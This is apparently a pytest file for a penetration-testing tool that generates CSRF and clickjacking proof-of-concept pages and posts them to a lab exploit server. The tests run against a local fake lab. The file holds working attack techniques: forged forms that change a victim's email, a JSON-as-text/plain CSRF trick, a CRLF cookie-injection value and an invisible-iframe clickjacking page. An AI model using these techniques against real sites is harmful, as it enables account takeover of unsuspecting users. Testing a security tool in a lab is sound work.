"""CSRF PoC / clickjacking generators and the exploit-server upload.

The browser tests serve the generated page from one local server and check, on a
fake lab, what a real headless Chromium actually sends when it opens it."""
from __future__ import annotations

import json
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qsl, urlsplit

import pytest

from blackwall import browser, cdp, config, db, pocgen

needs_browser = pytest.mark.skipif(browser.find_browser() is None, reason="no Chromium/Chrome on this machine")


# -- parsing -------------------------------------------------------------------------
def test_parse_urlencoded_post():
    r = pocgen.parse_request("POST", "https://lab.test/my-account/change-email?x=1",
                             [("Content-Type", "application/x-www-form-urlencoded")],
                             b"email=a%40b.c&csrf=T0K&empty=")
    assert r["method"] == "POST" and r["encoding"] == "urlencoded"
    assert r["url"] == "https://lab.test/my-account/change-email?x=1"   # POST keeps its query
    assert r["fields"] == [["email", "a@b.c"], ["csrf", "T0K"], ["empty", ""]]


def test_parse_get_moves_query_to_fields():
    r = pocgen.parse_request("GET", "https://lab.test/change?email=a%40b.c&_method=POST", [], None)
    assert r["url"] == "https://lab.test/change"
    assert r["fields"] == [["email", "a@b.c"], ["_method", "POST"]]


def test_parse_multipart_drops_files():
    body = (b"--XX\r\nContent-Disposition: form-data; name=\"email\"\r\n\r\nx@y.z\r\n"
            b"--XX\r\nContent-Disposition: form-data; name=\"avatar\"; filename=\"a.png\"\r\n"
            b"Content-Type: image/png\r\n\r\n\x89PNG\r\n--XX--\r\n")
    r = pocgen.parse_request("POST", "https://lab.test/u", [("Content-Type", "multipart/form-data; boundary=XX")], body)
    assert r["encoding"] == "multipart"
    assert r["fields"] == [["email", "x@y.z"]]
    assert any("avatar" in n for n in r["notes"])


def test_json_body_uses_text_plain_trick():
    r = pocgen.parse_request("POST", "https://lab.test/api", [("Content-Type", "application/json")],
                             b'{"email":"a@b.c"}')
    out = pocgen.csrf_poc(r, auto_submit=False)
    assert 'enctype="text/plain"' in out["html"]
    (name, value), = out["fields"]
    assert json.loads(name + "=" + value) == {"email": "a@b.c", "bw": "="}


# -- page shape ----------------------------------------------------------------------
def test_csrf_poc_escapes_and_submits():
    r = pocgen.parse_request("POST", "https://lab.test/c", [], b'q=%22%3E%3Cscript%3E')
    out = pocgen.csrf_poc(r)
    assert '<input type="hidden" name="q" value="&quot;&gt;&lt;script&gt;">' in out["html"]
    assert "HTMLFormElement.prototype.submit.call(document.getElementById('bw-form'));" in out["html"]
    assert out["html"].count("<script>") == 1


def test_csrf_poc_options():
    r = pocgen.parse_request("POST", "https://lab.test/c", [], b"email=x%40y.z&csrf=abc")
    out = pocgen.csrf_poc(r, fields=[["email", "x@y.z"]], method="GET", referrer="no-referrer")
    assert 'method="GET"' in out["html"] and "csrf" not in out["html"]
    assert '<meta name="referrer" content="no-referrer">' in out["html"]
    out = pocgen.csrf_poc(r, referrer="unsafe-url", referrer_query="lab.test")
    assert "Referrer-Policy: unsafe-url" in out["head"]
    assert "history.pushState('', '', '?' + \"lab.test\");" in out["html"]
    out = pocgen.csrf_poc(r, delivery="navigate")
    assert out["method"] == "GET"
    assert 'document.location = "https://lab.test/c?email=x%40y.z&csrf=abc";' in out["html"]
    with pytest.raises(ValueError):
        pocgen.csrf_poc(r, method="PUT")


def test_clickjacking_page():
    out = pocgen.clickjacking_poc("https://lab.test/my-account?email=a@b.c",
                                  decoys=[{"text": "Click me first", "top": 480, "left": 60},
                                          {"text": "<b>next</b>", "top": 290, "left": 200}],
                                  opacity=0.0001, sandbox=True)
    h = out["html"]
    assert 'opacity: 0.0001' in h and 'sandbox="allow-forms"' in h
    assert 'src="https://lab.test/my-account?email=a@b.c"' in h
    assert "top: 480px; left: 60px" in h and "&lt;b&gt;next&lt;/b&gt;" in h
    with pytest.raises(ValueError):
        pocgen.clickjacking_poc("javascript:alert(1)", decoys=[{}])


def test_exploit_form_fields():
    body = pocgen.exploit_form("/exploit", "HTTP/1.1 200 OK\r\nX: y", "<p>hi</p>", "STORE", True)
    assert parse_qsl(body.decode()) == [("urlIsHttps", "on"), ("responseFile", "/exploit"),
                                        ("responseHead", "HTTP/1.1 200 OK\nX: y"),
                                        ("responseBody", "<p>hi</p>"), ("formAction", "STORE")]


# -- fake lab + exploit server --------------------------------------------------------
class _Lab(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    page = ""
    seen: list = []

    def log_message(self, *a):
        pass

    def _send(self, body: bytes, ctype="text/html", extra=()):
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        for k, v in extra:
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _record(self, method):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        _Lab.seen.append({"method": method, "path": self.path, "body": body,
                          "ctype": self.headers.get("Content-Type"), "cookie": self.headers.get("Cookie"),
                          "referer": self.headers.get("Referer")})
        return body

    def do_GET(self):
        u = urlsplit(self.path)
        if u.path == "/exploit":
            return self._send(_Lab.page.encode())
        if u.path == "/login":
            return self._send(b"ok", extra=[("Set-Cookie", "session=s3cr3t; Path=/")])
        if u.path == "/set":
            return self._send(b"not an image", extra=[("Set-Cookie", "csrfKey=k1; Path=/")])
        self._record("GET")
        self._send(b"done")

    def do_POST(self):
        body = self._record("POST")
        if self.path == "/":                         # exploit server (PortSwigger's behaviour)
            if b"formAction=DELIVER_TO_VICTIM" in body:
                self.send_response(302)
                self.send_header("Location", "/deliver-to-victim")
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
            return self._send(b"stored")
        self._send(b"done")


@pytest.fixture
def lab():
    _Lab.seen = []
    srv = ThreadingHTTPServer(("127.0.0.1", 0), _Lab)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{srv.server_address[1]}"
    srv.shutdown()


def _open_in_browser(lab_origin: str, html: str, want: int = 1, timeout: float = 20.0) -> list:
    _Lab.page = html
    with cdp.Browser(None, timeout=90) as b:
        s = b.new_page()
        b.call("Page.enable", {}, s)
        b.call("Page.navigate", {"url": lab_origin + "/login"}, s)
        time.sleep(0.5)
        b.call("Page.navigate", {"url": lab_origin + "/exploit"}, s)
        end = time.time() + timeout
        while time.time() < end:
            hits = [x for x in _Lab.seen if x["path"].startswith("/my-account")]
            if len(hits) >= want:
                return hits
            time.sleep(0.2)
    return [x for x in _Lab.seen if x["path"].startswith("/my-account")]


@needs_browser
def test_browser_sends_post_poc(lab):
    r = pocgen.parse_request("POST", lab + "/my-account/change-email",
                             [("Content-Type", "application/x-www-form-urlencoded")], b"email=old%40x.y&csrf=abc")
    out = pocgen.csrf_poc(r, fields=[["email", "pwned@evil.test"]])
    hit, = _open_in_browser(lab, out["html"])
    assert hit["method"] == "POST" and hit["body"] == b"email=pwned%40evil.test"
    assert "session=s3cr3t" in (hit["cookie"] or "")


@needs_browser
def test_browser_sends_json_as_text_plain(lab):
    r = pocgen.parse_request("POST", lab + "/my-account/api", [("Content-Type", "application/json")],
                             b'{"email":"pwned@evil.test","admin":true}')
    hit, = _open_in_browser(lab, pocgen.csrf_poc(r)["html"])
    assert hit["ctype"].startswith("text/plain")
    assert json.loads(hit["body"]) == {"email": "pwned@evil.test", "admin": True, "bw": "="}


@needs_browser
def test_browser_prestep_then_get_without_referer(lab):
    r = pocgen.parse_request("GET", lab + "/my-account/change-email?email=a%40b.c&_method=POST", [], None)
    out = pocgen.csrf_poc(r, prestep_url=lab + "/set?x=%0d%0aSet-Cookie:%20csrfKey=k1", referrer="no-referrer")
    hit, = _open_in_browser(lab, out["html"])
    assert hit["method"] == "GET" and hit["path"] == "/my-account/change-email?email=a%40b.c&_method=POST"
    assert "csrfKey=k1" in hit["cookie"] and hit["referer"] is None


@needs_browser
def test_browser_navigate_delivery(lab):
    r = pocgen.parse_request("POST", lab + "/my-account/change-email", [], b"email=n%40v.w")
    hit, = _open_in_browser(lab, pocgen.csrf_poc(r, delivery="navigate")["html"])
    assert hit["method"] == "GET" and hit["path"].endswith("?email=n%40v.w")


# -- API -----------------------------------------------------------------------------
def test_api_csrf_from_history(api):
    conn = db.connect()
    try:
        fid = db.insert_flow(conn, source="proxy", method="POST", scheme="https", host="lab.test", port=443,
                             path="/my-account/change-email", url="https://lab.test/my-account/change-email",
                             http_version="HTTP/1.1",
                             req_headers=[("Content-Type", "application/x-www-form-urlencoded")],
                             req_body=b"email=a%40b.c&csrf=xyz")
    finally:
        conn.close()
    res = api.post("/api/poc/csrf", json={"flow_id": fid})
    assert res.status_code == 200, res.text
    d = res.json()
    assert d["fields"] == [["email", "a@b.c"], ["csrf", "xyz"]] and 'action="https://lab.test/my-account/change-email"' in d["html"]
    d = api.post("/api/poc/csrf", json={"flow_id": fid, "fields": [["email", "e@v.l"]]}).json()
    assert "xyz" not in d["html"]
    assert api.post("/api/poc/csrf", json={"flow_id": 999999}).status_code == 404
    assert api.post("/api/poc/clickjacking", json={"url": "https://lab.test/my-account"}).status_code == 200


def test_api_exploit_server_store(api, lab):
    res = api.post("/api/poc/exploit-server", json={"server": lab, "html": "<p>x</p>", "action": "STORE"})
    assert res.status_code == 200, res.text
    d = res.json()
    assert d["ok"] and d["exploit_url"] == lab + "/exploit"
    sent = dict(parse_qsl(_Lab.seen[-1]["body"].decode()))
    assert sent == {"responseFile": "/exploit", "responseHead": pocgen.DEFAULT_HEAD,
                    "responseBody": "<p>x</p>", "formAction": "STORE"}
    flow = api.get(f"/api/flows/{d['flow_id']}").json()
    assert flow["source"] == "exploit"


def test_api_exploit_server_delivery_follows_the_redirect(api, lab):
    """The real server delivers on GET /deliver-to-victim, after the POST's 302."""
    d = api.post("/api/poc/exploit-server", json={"server": lab, "html": "<p>x</p>",
                                                  "action": "DELIVER_TO_VICTIM"}).json()
    assert d["ok"] and d["location"] == "/deliver-to-victim" and len(d["flow_ids"]) == 2
    assert _Lab.seen[-1]["method"] == "GET" and _Lab.seen[-1]["path"] == "/deliver-to-victim"


def test_api_exploit_server_respects_scope(api, lab):
    before = dict(config.load())
    config.save(dict(before, scope_enabled=True, allowed_hosts=["lab.test"]))
    try:
        res = api.post("/api/poc/exploit-server", json={"server": lab, "html": "x"})
        assert res.status_code == 403
    finally:
        config.save(before)
